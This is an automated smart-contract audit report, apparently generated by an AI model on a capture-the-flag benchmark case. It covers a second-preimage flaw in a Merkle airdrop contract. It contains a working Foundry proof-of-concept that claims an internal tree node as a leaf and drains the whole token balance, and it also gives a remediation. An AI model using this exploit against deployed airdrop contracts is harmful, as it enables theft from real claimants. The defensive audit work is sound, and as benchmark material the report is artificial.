# Ultrafuzz report

| Issue id | Title |
| --- | --- |
| H-01 | [[H-01] - 64-byte leaf encoding allows an internal Merkle node to be claimed as a leaf and drain the airdrop](#h-01---64-byte-leaf-encoding-allows-an-internal-merkle-node-to-be-claimed-as-a-leaf-and-drain-the-airdrop) |

The report contains 1 issues, with severity distribution 1 high, 0 medium, and 0 low.

Ultrafuzz is an automated smart-contract fuzzing campaign assistant. Issues below are machine-generated findings that must be manually validated. This report is not a security review and does not guarantee the protocol is secure.

## Run summary

- Run ID: `ctfbench-case-04-ultrafuzz`
- Repository: `unavailable`
- Commit: `unavailable`
- Elapsed time: `~0m 41s (share of a 7m 38s single-session run over 11 cases)`
- Models used: `Claude (Kiro workflow default model; the exact model version string is not exposed inside the session)`
- Tokens used: `unavailable`
- Estimated spend: `unavailable`
- Audit profile: `default (reduced, manually executed; see run.md)`

Target: `src/Contract.sol`, `MerkleAirdrop`, a Merkle-proof airdrop with partial payouts.

## [H-01] - 64-byte leaf encoding allows an internal Merkle node to be claimed as a leaf and drain the airdrop

Attacker can submit an internal tree node as a leaf which leads to the whole airdrop balance being paid out to an address nobody controls. The leaf is `keccak256(abi.encodePacked(uint96 nonce, address receiver, uint256 amount))`, which is exactly 64 bytes, the same length as the preimage `computedHash || proofElement` that `verifyProof` hashes for internal nodes. Splitting a sorted pair of child hashes into `nonce` (first 12 bytes), `receiver` (next 20 bytes) and `amount` (second hash as a huge integer) gives a `leaf` equal to the parent node, and the remaining siblings form a valid proof. Because `amount` is about 2^255, the `payouts[leaf] + payout <= amount` cap allows any `payout`, so one call transfers the full balance and legitimate claimants can no longer be paid.

### Severity

- **Impact**: High: The entire token balance leaves the contract; real claimants lose their allocation.
- **Likelihood**: Medium: Any external account that knows the tree (usually published so users can build proofs) can do it with one public `claim` call.
- **Source nodes**: `goal-roaming`, `dynamic:class:scsvs-crypto-merkle`, `encode-decode`

### Proof of Concept

1. Sponsor deploys a 4-leaf tree funded with 400 tokens.
2. Attacker sets `nonce`, `receiver`, `amount` from the sorted children of node `n01` and passes `[n23]` as proof.
3. `claim` pays 400 tokens to `receiver = address(uint160(uint256(lo)))`.
4. A legitimate claim for leaf 0 now reverts for lack of balance.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import "target/Contract.sol";

contract Tok is ERC20 {
    constructor() ERC20("T", "T") { _mint(msg.sender, 1e30); }
}

contract SecondPreimageTest is Test {
    Tok token;
    MerkleAirdrop drop;
    bytes32[4] leaves;
    bytes32 n01;
    bytes32 n23;
    bytes32 root;

    function h(bytes32 a, bytes32 b) internal pure returns (bytes32) {
        return a <= b ? keccak256(abi.encodePacked(a, b)) : keccak256(abi.encodePacked(b, a));
    }

    function setUp() public {
        token = new Tok();
        for (uint96 i = 0; i < 4; i++) {
            leaves[i] = keccak256(abi.encodePacked(i, address(uint160(0x1000 + i)), uint256(100e18)));
        }
        n01 = h(leaves[0], leaves[1]);
        n23 = h(leaves[2], leaves[3]);
        root = h(n01, n23);
        drop = new MerkleAirdrop(IERC20(address(token)), root);
        token.transfer(address(drop), 400e18);
    }

    function test_legitClaim() public {
        bytes32[] memory proof = new bytes32[](2);
        proof[0] = leaves[1];
        proof[1] = n23;
        drop.claim(0, address(0x1000), 100e18, 100e18, proof);
        assertEq(token.balanceOf(address(0x1000)), 100e18);
    }

    function test_internalNodeAsLeafDrainsAirdrop() public {
        (bytes32 lo, bytes32 hi) = leaves[0] <= leaves[1] ? (leaves[0], leaves[1]) : (leaves[1], leaves[0]);
        // encodePacked(uint96 nonce, address receiver, uint256 amount) is 64 bytes == lo || hi
        uint96 nonce = uint96(bytes12(lo));
        address receiver = address(uint160(uint256(lo)));
        uint256 amount = uint256(hi);
        assertEq(keccak256(abi.encodePacked(nonce, receiver, amount)), n01);
        bytes32[] memory proof = new bytes32[](1);
        proof[0] = n23;
        address attacker = address(0xBAD);
        vm.prank(attacker);
        drop.claim(nonce, receiver, amount, 400e18, proof);
        assertEq(token.balanceOf(address(drop)), 0, "airdrop drained");
        assertEq(token.balanceOf(receiver), 400e18);
        // legitimate claimants can no longer be paid
        bytes32[] memory p = new bytes32[](2);
        p[0] = leaves[1];
        p[1] = n23;
        vm.expectRevert();
        drop.claim(0, address(0x1000), 100e18, 100e18, p);
    }
}
```

### Remediation

Hash leaves differently from internal nodes, for example `keccak256(bytes.concat(keccak256(abi.encode(nonce, receiver, amount))))` as in OpenZeppelin `MerkleProof`, so a 64-byte node preimage can never be a valid leaf.

## Property implementation coverage

`unavailable` (stateful invariant pipeline not run in this reduced mode).

## Goal search coverage

Threat goals and class goals were derived per case from the threat model; see the source nodes on each issue.

## Non-production outcomes

| Outcome | Classification | Reason |
| --- | --- | --- |
| Owner can replace `merkleRoot` at any time | `defensive-hardening` | `setMerkleRoot` lets the trusted owner redirect the remaining balance; reckless or malicious use of a trusted role is not a production bug under the report's trusted-role rule. |
